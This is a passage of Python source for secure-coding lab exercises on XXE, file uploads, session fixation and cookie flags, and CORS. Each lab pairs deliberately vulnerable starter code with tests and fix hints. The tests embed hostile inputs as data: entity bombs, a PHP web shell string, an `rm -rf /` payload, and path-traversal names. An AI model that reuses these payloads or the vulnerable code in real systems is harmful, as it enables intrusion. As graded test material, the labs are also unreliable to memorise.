        xml = '<!DOCTYPE f [<!ENTITY p SYSTEM "http://intranet.local/admin">]><feed><item><title>&p;</title></item></feed>'
        attempt(parse_feed, xml)
        assert not xmlkit_net(), "the feed importer made a request to %s" % xmlkit_net()
    '''),
    T("t2", "legit", "settings keep their values and entities like &lt;", r'''
        xml = '<settings><s name="motd">a &lt; b</s><s name="n">3</s></settings>'
        assert parse_settings(xml) == {"motd": "a < b", "n": "3"}
    ''', True),
    T("t3", "attack", "billion laughs", r'''
        reset()
        xml = ('<!DOCTYPE b [<!ENTITY a "' + "x" * 1000 + '"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]>'
               '<settings><s name="z">&c;</s></settings>')
        attempt(parse_settings, xml)
        assert not xmlkit_bomb()["hit"], "the document expanded without a limit (denial of service)"
    ''', True),
    T("t3", "attack", "bomb through the invoice and feed importers", r'''
        reset()
        big = '<!DOCTYPE b [<!ENTITY a "' + "y" * 1500 + '"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">]>'
        attempt(parse_invoice, big + '<invoice id="1"><customer>&b;</customer></invoice>')
        attempt(parse_feed, big + '<feed><item><title>&b;</title></item></feed>')
        assert not xmlkit_bomb()["hit"], "entity expansion was not limited in every importer"
    '''),
    T("t3", "legit", "CDATA, character references and attributes still parse", r'''
        assert parse_feed('<feed><item><title><![CDATA[Q&A <live>]]></title></item><item><title>caf&#233;</title></item></feed>') == ["Q&A <live>", "café"]
        assert parse_settings('<settings><s name="a">&amp;&lt;&gt;</s></settings>') == {"a": "&<>"}
    ''', True),
    T("t3", "legit", "a document with a harmless internal subset is either parsed or refused cleanly", r'''
        xml = '<!DOCTYPE settings [<!ENTITY co "Acme">]><settings><s name="company">&co;</s></settings>'
        try:
            r = parse_settings(xml)
        except xmlkit.XMLSecurityError:
            r = {"company": "Acme"}
        assert r in ({"company": "Acme"}, {"company": "&co;"}), r
    '''),
]

code_lab(
    "sec-xxe-xml-parsing", title="Finance portal: XML External Entity attacks on three importers",
    ticket=("The invoice, settings and partner-feed importers all parse uploaded XML with default parser options. A pen-tester "
            "read /etc/passwd and a secrets file through an external entity, made the server call the cloud metadata address, and "
            "took the service down with a billion-laughs document. Configure the parser safely (or refuse DOCTYPEs) in every "
            "importer without breaking normal documents."),
    starter={"app.py": XXE_APP}, order=["app.py"], helpers=XXE_HELPERS, tests=XXE_TESTS, open_file="app.py", prelude=XXE_PRELUDE,
    extra_files={"xmlkit_notes.txt": XXE_NOTES}, extra_readonly=("xmlkit_notes.txt",),
    task_defs=[
        ("t1", "No importer discloses a local file through an external entity, and ordinary invoices still parse",
         "Pass resolve_entities=False (or forbid_dtd=True) in EVERY xmlkit.parse call; fix the helper once and call it from all three importers."),
        ("t2", "No importer makes a network request (entity or external DTD)",
         "load_external_dtd=False and allow_network=False, or forbid_dtd=True so the DOCTYPE never gets processed."),
        ("t3", "Entity expansion bombs are stopped in every importer, while CDATA, character references and normal documents still work",
         "forbid_dtd=True ends the bomb class entirely; otherwise set max_entity_expansion to a small number such as 10000."),
    ],
    limits=["xmlkit is a model of libxml-style options, not a real parser: only SYSTEM/internal general entities, an external DTD URL and nested expansion are modelled. Parameter-entity exfiltration chains are not.",
            "The 'disk' is a dictionary and every network fetch is recorded, nothing leaves the sandbox."],
    grading="Hidden cases: file, network and expansion-bomb documents through each importer, plus normal documents, run against your app.py.")

# ══ 17. File upload ══════════════════════════════════════════════════════════════════════════════════════════════════════

UPLOAD_APP = '''\
# app.py - avatar and document upload handler. `content` is the uploaded bytes, `declared_type` the browser's Content-Type.
import os

MAX_BYTES = 2 * 1024 * 1024
UPLOAD_DIR = "/srv/uploads"


def handle_upload(filename, content, declared_type):
    """Return {"ok": True, "stored_path": <path under UPLOAD_DIR>, "type": <mime>} or {"ok": False, "error": str}."""
    path = os.path.join(UPLOAD_DIR, filename)
    return {"ok": True, "stored_path": path, "type": declared_type}
'''

UPLOAD_HELPERS = '''\
import posixpath

PNG = b"\\x89PNG\\r\\n\\x1a\\n" + b"\\x00" * 64
JPG = b"\\xff\\xd8\\xff\\xe0" + b"\\x00" * 64 + b"\\xff\\xd9"
PDF = b"%PDF-1.7\\n" + b"x" * 64 + b"\\n%%EOF"
GIF = b"GIF89a" + b"\\x00" * 32
PHP = b"<?php system($_GET['c']); ?>"
HTML = b"<html><script>alert(1)</script></html>"
SVG = b"<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>"

def up(name, content, ctype="image/png"):
    try:
        return handle_upload(name, content, ctype)
    except Exception as exc:
        return {"ok": False, "error": "raised %s" % type(exc).__name__}

def stored(r):
    p = r.get("stored_path", "")
    return p

def safe_location(r):
    p = posixpath.normpath(stored(r))
    return p.startswith(UPLOAD_DIR.rstrip("/") + "/") and "\\x00" not in p
'''

UPLOAD_TESTS = [
    T("t1", "attack", "a script renamed to .png", r'''
        for payload in (PHP, HTML, b"#!/bin/sh\nrm -rf /\n", b"MZ\x90\x00" + b"\x00" * 32):
            r = up("avatar.png", payload, "image/png")
            assert not r.get("ok"), "non-image content stored as .png: %r" % payload[:12]
    ''', True),
    T("t1", "attack", "declared type lies about the content", r'''
        r = up("report.pdf", PHP, "application/pdf"); assert not r.get("ok"), "PHP accepted as a PDF"
        r = up("pic.jpg", PNG, "image/gif")
        assert not r.get("ok") or r.get("type") == "image/png", "the stored type must follow the CONTENT (image/png), not the browser header; got %r" % r.get("type")
    '''),
    T("t1", "attack", "scriptable image formats", r'''
        for name, payload, ct in (("logo.svg", SVG, "image/svg+xml"), ("page.html", HTML, "text/html"), ("x.htm", HTML, "text/html"), ("x.svgz", SVG, "image/svg+xml")):
            assert not up(name, payload, ct).get("ok"), "%s is a script carrier and must be refused" % name
    '''),
    T("t1", "legit", "real png, jpeg, pdf and gif", r'''
        for name, payload, ct in (("a.png", PNG, "image/png"), ("b.jpg", JPG, "image/jpeg"), ("c.pdf", PDF, "application/pdf"), ("d.gif", GIF, "image/gif")):
            r = up(name, payload, ct)
            assert r.get("ok"), "a genuine %s upload was refused: %s" % (name, r.get("error"))
            assert r.get("type") == ct, "type %r" % r.get("type")
    ''', True),
    T("t2", "attack", "traversal and absolute names", r'''
        for name in ("../../etc/cron.d/job.png", "/etc/passwd.png", "..\\..\\windows\\x.png", "a/../../b.png", "..%2f..%2fx.png"):
            r = up(name, PNG)
            assert not r.get("ok") or safe_location(r), "stored outside the upload directory: %r" % stored(r)
    ''', True),
    T("t2", "attack", "double extensions and null bytes", r'''
        for name in ("shell.php.png", "shell.png.php", "x.php%00.png", "x.php\x00.png", "evil.phtml", "a.jsp.png", "a.PhP"):
            r = up(name, PNG)
            if r.get("ok"):
                base = posixpath.basename(stored(r)).lower()
                assert not any(x in base for x in (".php", ".phtml", ".jsp", ".asp", "\x00")), "the stored name %r still carries an executable extension" % base
                assert safe_location(r)
    ''', True),
    T("t2", "attack", "predictable or overwriting names", r'''
        r1 = up("me.png", PNG); r2 = up("me.png", PNG)
        assert r1.get("ok") and r2.get("ok")
        assert stored(r1) != stored(r2), "two uploads with the same name overwrite each other: names must be unique"
        assert "me" not in posixpath.basename(stored(r1)), "the stored name should not reuse the client's file name"
    '''),
    T("t2", "legit", "the extension follows the detected type", r'''
        r = up("Holiday Photo (1).JPG", JPG, "image/jpeg")
        assert r.get("ok") and stored(r).lower().endswith((".jpg", ".jpeg")), r
        r = up("scan.PDF", PDF, "application/pdf")
        assert r.get("ok") and stored(r).lower().endswith(".pdf"), r
        assert safe_location(r)
    ''', True),
    T("t3", "attack", "oversize and empty files", r'''
        assert not up("big.png", PNG + b"\x00" * (2 * 1024 * 1024 + 1)).get("ok"), "a file over MAX_BYTES was accepted"
        assert not up("empty.png", b"").get("ok"), "an empty file was accepted"
    ''', True),
    T("t3", "attack", "polyglot with a script after a valid header", r'''
        r = up("poly.gif", GIF + b"<?php eval($_POST[1]); ?>", "image/gif")
        assert not r.get("ok"), "a GIF with an embedded PHP tail was accepted"
        r = up("poly.png", PNG + b"<script>alert(1)</script>", "image/png")
        assert not r.get("ok"), "a PNG with an embedded script tail was accepted"
    '''),
    T("t3", "legit", "a file exactly at the limit and ordinary names", r'''
        body = PNG + b"\x00" * (2 * 1024 * 1024 - len(PNG))
        assert len(body) == 2 * 1024 * 1024
        assert up("max.png", body).get("ok"), "a file of exactly MAX_BYTES must be accepted"
        assert up("naïve café.png", PNG).get("ok"), "accented names must work"
    '''),
]

code_lab(
    "sec-file-upload-validate", title="Avatar upload: validate content, name and size",
    ticket=("The upload handler stores whatever it is given under whatever name it is given. Attackers uploaded shell.php.png, "
            "an SVG with script, and a file named ../../etc/cron.d/job. Decide the type from the CONTENT (magic bytes), "
            "store under a server-generated name with an extension derived from the detected type, refuse script carriers, "
            "and enforce the size limit, while genuine PNG, JPEG, GIF and PDF files keep working."),
    starter={"app.py": UPLOAD_APP}, order=["app.py"], helpers=UPLOAD_HELPERS, tests=UPLOAD_TESTS, open_file="app.py",
    task_defs=[
        ("t1", "Only real PNG/JPEG/GIF/PDF content is accepted (checked by magic bytes, not by the extension or Content-Type); SVG and HTML are refused",
         "Match the first bytes against known signatures and derive 'type' from the match; reject anything else."),
        ("t2", "The stored path is a server-generated unique name inside UPLOAD_DIR with an extension from the detected type, whatever the client sent",
         "name = uuid4().hex + ext_for(type); never use the client's name or its extension; os.path.join(UPLOAD_DIR, name)."),
        ("t3", "Size is capped at MAX_BYTES, empty files and files with script content after a valid header are refused",
         "len(content) must be 1..MAX_BYTES; for images check the trailer/structure or search the payload for '<?' and '<script' markers."),
    ],
    limits=["Files are byte strings and nothing is written to disk; the 'stored_path' is what would be written. Real services also re-encode images and serve uploads from a separate domain without execute permission.",
            "Magic-byte checks cannot prove a file is harmless; they close the extension and Content-Type lies this lab models."],
    grading="Hidden cases: traversal, double-extension, null-byte, script-carrier, polyglot and size cases plus genuine uploads, run against your handle_upload.")

# ══ 18. Session fixation and cookie flags ════════════════════════════════════════════════════════════════════════════════

SESS_APP = '''\
# app.py - server-side sessions. `now` is the current time in seconds (injected so the checks can move the clock).
import time

STORE = {}
_counter = [1000]


def new_session_id():
    _counter[0] += 1
    return "S" + str(_counter[0])


def start_anonymous(now=None):
    """A visitor with no cookie gets an anonymous session (shopping cart). Returns the session id."""
    sid = new_session_id()
    STORE[sid] = {"user": None, "created": now or time.time(), "last": now or time.time(), "cart": []}
    return sid


def login(sid, user, password, now=None):
    """Return the session id the browser must use after login, or None when the credentials are wrong."""
    if password != "correct-horse":
        return None
    sess = STORE.setdefault(sid, {"cart": [], "created": now or time.time()})
    sess["user"] = user
    sess["last"] = now or time.time()
    return sid


def current_user(sid, now=None):
    sess = STORE.get(sid)
    return sess["user"] if sess else None


def logout(sid):
    pass


def cookie_header(sid):
    return "sid=" + sid
'''

SESS_HELPERS = '''\
import hashlib, re

def reset():
    STORE.clear()

def attempt(fn, *a, **k):
    try:
        return fn(*a, **k)
    except Exception:
        return None

T0 = 1_700_000_000
'''

SESS_TESTS = [
    T("t1", "attack", "session fixation: the id set before login must not survive login", r'''
        reset(); sid = start_anonymous(T0)
        new = login(sid, "alice", "correct-horse", T0 + 5)
        assert new and new != sid, "login kept the pre-login session id: an attacker who planted it now owns the session"
        assert current_user(sid, T0 + 6) is None, "the old (pre-login) id is still logged in"
        assert current_user(new, T0 + 6) == "alice"
    ''', True),
    T("t1", "attack", "the cart survives but only under the new id", r'''
        reset(); sid = start_anonymous(T0); STORE[sid]["cart"].append("sku-1")
        new = login(sid, "alice", "correct-horse", T0 + 5)
        assert new and STORE[new].get("cart") == ["sku-1"], "the anonymous cart must carry over to the new session"
        assert sid not in STORE or STORE[sid].get("user") is None
    '''),
    T("t1", "attack", "a failed login must not authenticate or rotate the victim's session", r'''
        reset(); sid = start_anonymous(T0)
        assert login(sid, "alice", "wrong", T0 + 1) is None
        assert current_user(sid, T0 + 2) is None
    '''),
    T("t1", "attack", "session ids are guessable", r'''
        reset(); ids = [start_anonymous(T0) for _ in range(30)]
        assert len(set(ids)) == 30
        assert all(len(i) >= 22 for i in ids), "session ids shorter than 128 bits of entropy (>= 22 URL-safe characters)"
        nums = [int(re.sub(r"\D", "", i) or 0) for i in ids]
        assert not all(b - a == 1 for a, b in zip(nums, nums[1:])), "session ids are sequential"
        assert not any(i == hashlib.md5(str(T0).encode()).hexdigest() for i in ids)
    ''', True),
    T("t1", "legit", "normal login", r'''
        reset(); sid = start_anonymous(T0)
        new = login(sid, "alice", "correct-horse", T0 + 5)
        assert new and current_user(new, T0 + 10) == "alice"
        assert login("never-issued", "bob", "correct-horse", T0 + 5), "a login with no prior session must still work"
    ''', True),
    T("t2", "attack", "cookie flags", r'''
        h = cookie_header("abc").lower()
        for need in ("httponly", "secure", "samesite=lax", "path=/"):
            if need == "samesite=lax":
                assert "samesite=lax" in h or "samesite=strict" in h, "add SameSite"
            else:
                assert need in h, "the session cookie lacks %s" % need
        assert "max-age" not in h or int(re.search(r"max-age=(\\d+)", h).group(1)) <= 8 * 3600, "persistent cookie lives longer than the 8 h absolute limit"
    ''', True),
    T("t2", "attack", "cookie prefix and id exposure", r'''
        h = cookie_header("abc")
        assert h.startswith("__Host-sid=") or h.startswith("__Secure-sid=") or h.startswith("sid="), h
        assert "domain=" not in h.lower(), "a Domain attribute shares the cookie with every sibling subdomain; omit it (use __Host-)"
    '''),
    T("t2", "legit", "the cookie still carries the id", r'''
        h = cookie_header("abc123XYZ")
        assert "abc123XYZ" in h and h.split(";")[0].endswith("abc123XYZ")
    ''', True),
    T("t3", "attack", "logout must kill the session server side", r'''
        reset(); sid = start_anonymous(T0); new = login(sid, "alice", "correct-horse", T0 + 1)
        logout(new)
        assert current_user(new, T0 + 2) is None, "the session id still works after logout (replay of a stolen cookie)"
    ''', True),
    T("t3", "attack", "idle timeout of 30 minutes", r'''
        reset(); sid = start_anonymous(T0); new = login(sid, "alice", "correct-horse", T0 + 1)
        assert current_user(new, T0 + 20 * 60) == "alice"
        assert current_user(new, T0 + 20 * 60 + 31 * 60) is None, "the session survived 31 minutes without activity"
    ''', True),
    T("t3", "attack", "absolute lifetime of 8 hours even with constant activity", r'''
        reset(); sid = start_anonymous(T0); new = login(sid, "alice", "correct-horse", T0 + 1)
        t = T0 + 1
        for _ in range(17):
            t += 29 * 60
            current_user(new, t)
        assert t - T0 > 8 * 3600
        assert current_user(new, t) is None, "an always-active session lived beyond 8 hours"
    '''),
    T("t3", "legit", "activity extends the idle window", r'''
        reset(); sid = start_anonymous(T0); new = login(sid, "alice", "correct-horse", T0 + 1)
        t = T0 + 1
        for _ in range(6):
            t += 25 * 60
            assert current_user(new, t) == "alice", "an active user was logged out at +%d min" % ((t - T0) // 60)
    ''', True),
]

code_lab(
    "sec-session-fixation-cookies", title="Session handling: fixation, weak ids, cookie flags and logout",
    ticket=("A tester planted a session id in a victim's browser before login and rode it afterwards; ids are a counter, the cookie "
            "has no flags, logout does nothing and sessions never expire. Rotate the id on login (keeping the anonymous cart), "
            "generate unguessable ids, set the cookie flags, make logout real and enforce a 30 minute idle and 8 hour absolute lifetime."),
    starter={"app.py": SESS_APP}, order=["app.py"], helpers=SESS_HELPERS, tests=SESS_TESTS, open_file="app.py",
    task_defs=[
        ("t1", "login issues a NEW unguessable session id, drops the old one and keeps the cart; ids are >= 128 bits of randomness",
         "secrets.token_urlsafe(32); in login() copy the old session data to a new id, delete the old key, return the new id."),
        ("t2", "The cookie has HttpOnly, Secure, SameSite and Path=/, no Domain, and no lifetime beyond 8 hours",
         "'__Host-sid=' + sid + '; Path=/; HttpOnly; Secure; SameSite=Lax' (the __Host- prefix forbids Domain)."),
        ("t3", "logout deletes the session; idle sessions die after 30 minutes and every session after 8 hours; activity extends only the idle window",
         "Keep 'created' and 'last'; current_user(sid, now) deletes the session and returns None when now-last > 1800 or now-created > 28800, else updates last."),
    ],
    limits=["Time is injected as the `now` argument, so no real clock is involved. Browsers enforce cookie flags; here the header text is what is checked."],
    grading="Hidden cases: pre-login id reuse, failed login, id entropy, cookie attributes, logout replay, idle and absolute expiry, and legitimate activity, run against your app.py.")

# ══ 19. CORS ═════════════════════════════════════════════════════════════════════════════════════════════════════════════

CORS_APP = '''\
# app.py - CORS handling for api.acme.test. `headers` is the request's headers dict; the function returns (status, response headers).
TRUSTED = ["https://app.acme.test", "https://admin.acme.test"]


def cors(method, path, headers):
    origin = headers.get("Origin")
    out = {}
    if origin:
        out["Access-Control-Allow-Origin"] = origin
        out["Access-Control-Allow-Credentials"] = "true"
        out["Access-Control-Allow-Methods"] = "*"
        out["Access-Control-Allow-Headers"] = "*"
    return 200, out
'''

CORS_HELPERS = '''\
def acao(origin, path="/v1/account", method="GET", extra=None):
    h = {"Origin": origin} if origin is not None else {}
    h.update(extra or {})
    status, out = cors(method, path, h)
    return status, {k.lower(): v for k, v in out.items()}
'''

CORS_TESTS = [
    T("t1", "attack", "an untrusted origin gets no allow header", r'''
        for o in ("https://evil.example", "http://app.acme.test", "https://app.acme.test:8443", "https://app.acme.test.evil.example",
                  "https://evil-app.acme.test", "https://xapp.acme.test", "https://app.acme.test@evil.example", "null", "file://", "https://APP.ACME.TEST.evil.example"):
            _, h = acao(o)
            assert "access-control-allow-origin" not in h, "origin %r was allowed (%s)" % (o, h.get("access-control-allow-origin"))
            assert h.get("access-control-allow-credentials") != "true", "credentials were enabled for %r" % o
    ''', True),
    T("t1", "attack", "wildcard with credentials", r'''
        for o in ("https://app.acme.test", "https://evil.example", None):
            _, h = acao(o)
            assert not (h.get("access-control-allow-origin") == "*" and h.get("access-control-allow-credentials") == "true"), "* together with credentials"
            if h.get("access-control-allow-credentials") == "true":
                assert h.get("access-control-allow-origin") == o, "credentials need an exact echoed origin"
    '''),
    T("t1", "legit", "the two trusted origins work with credentials", r'''
        for o in TRUSTED:
            _, h = acao(o)
            assert h.get("access-control-allow-origin") == o, "trusted origin %s got %r" % (o, h.get("access-control-allow-origin"))
            assert h.get("access-control-allow-credentials") == "true"
    ''', True),
    T("t1", "legit", "same-origin and non-browser requests (no Origin header) still succeed", r'''
        status, h = acao(None)
        assert status == 200 and "access-control-allow-origin" not in h
    '''),
    T("t2", "attack", "responses that vary by Origin must say so", r'''
        for o in ("https://app.acme.test", "https://evil.example", None):
            _, h = acao(o)
            assert "origin" in h.get("vary", "").lower(), "Vary: Origin missing for origin %r: a shared cache can serve one origin's headers to another" % (o,)
    ''', True),
    T("t2", "attack", "no blanket method or header allowance", r'''
        _, h = acao("https://app.acme.test", method="OPTIONS", extra={"Access-Control-Request-Method": "DELETE"})
        assert h.get("access-control-allow-methods", "") != "*", "Allow-Methods must list methods explicitly when credentials are on"
        assert h.get("access-control-allow-headers", "") != "*"
    '''),
    T("t2", "legit", "trusted preflight lists the real methods and headers", r'''
        status, h = acao("https://app.acme.test", method="OPTIONS", extra={"Access-Control-Request-Method": "POST", "Access-Control-Request-Headers": "content-type, authorization"})
        assert status in (200, 204)
        methods = {m.strip().upper() for m in h.get("access-control-allow-methods", "").split(",")}
        assert {"GET", "POST"} <= methods and "TRACE" not in methods and "CONNECT" not in methods, methods
        hdrs = {m.strip().lower() for m in h.get("access-control-allow-headers", "").split(",")}
        assert {"content-type", "authorization"} <= hdrs, hdrs
    ''', True),
    T("t3", "attack", "untrusted preflight is refused", r'''
        status, h = acao("https://evil.example", method="OPTIONS", extra={"Access-Control-Request-Method": "DELETE"})
        assert "access-control-allow-origin" not in h and "access-control-allow-methods" not in h, "an untrusted preflight got allow headers"
        assert status in (200, 204, 400, 403), status
    ''', True),
    T("t3", "attack", "a disallowed method from a trusted origin", r'''
        _, h = acao("https://app.acme.test", method="OPTIONS", extra={"Access-Control-Request-Method": "TRACE"})
        methods = {m.strip().upper() for m in h.get("access-control-allow-methods", "").split(",")}
        assert "TRACE" not in methods
    '''),
    T("t3", "legit", "a public endpoint may answer * without credentials", r'''
        _, h = acao("https://anywhere.example", path="/public/prices")
        assert h.get("access-control-allow-origin") in ("*", "https://anywhere.example"), "public data should be readable cross-origin"
        assert h.get("access-control-allow-credentials") != "true", "never send credentials to arbitrary origins, even on public data"
        _, h2 = acao("https://anywhere.example", path="/v1/account")
        assert "access-control-allow-origin" not in h2, "the private API must stay closed to unknown origins"
    ''', True),
]

code_lab(
    "sec-cors-origin-reflect", title="API gateway: CORS that reflects any Origin with credentials",
    ticket=("The API echoes every Origin header back with Allow-Credentials: true, so any website a logged-in customer visits can read "
            "their account data. Allow exactly the two trusted front-ends (full origin, scheme and port), never reflect others or `null`, "
            "send Vary: Origin, answer preflights with explicit methods and headers, and let /public/* be readable by anyone without credentials."),
    starter={"app.py": CORS_APP}, order=["app.py"], helpers=CORS_HELPERS, tests=CORS_TESTS, open_file="app.py",
    task_defs=[
        ("t1", "Only the exact trusted origins get Allow-Origin and credentials; lookalikes, http, other ports and null get nothing; no-Origin requests are unaffected",
         "if origin in TRUSTED (exact string match, no endswith/startswith/in-substring) set ACAO to that origin and ACAC to true."),
        ("t2", "Vary: Origin is always present, and preflight answers list explicit methods and the requested headers instead of *",
         "out['Vary'] = 'Origin'; for OPTIONS return Allow-Methods 'GET, POST, PUT, PATCH, DELETE' and echo only headers from a fixed allow-list."),
        ("t3", "Untrusted and disallowed preflights get no allow headers, and /public/* answers * without credentials",
         "Handle OPTIONS before the generic branch; for path.startswith('/public/') return ACAO '*' and never ACAC."),
    ],
    limits=["Headers are plain dictionaries; browsers apply the CORS rules, here the headers are checked directly against the Fetch specification's rules for the common cases."],
    grading="Hidden cases: ten lookalike/downgrade/null origins, credentials-with-wildcard, Vary, preflight method and header lists, and public paths, run against your cors().")
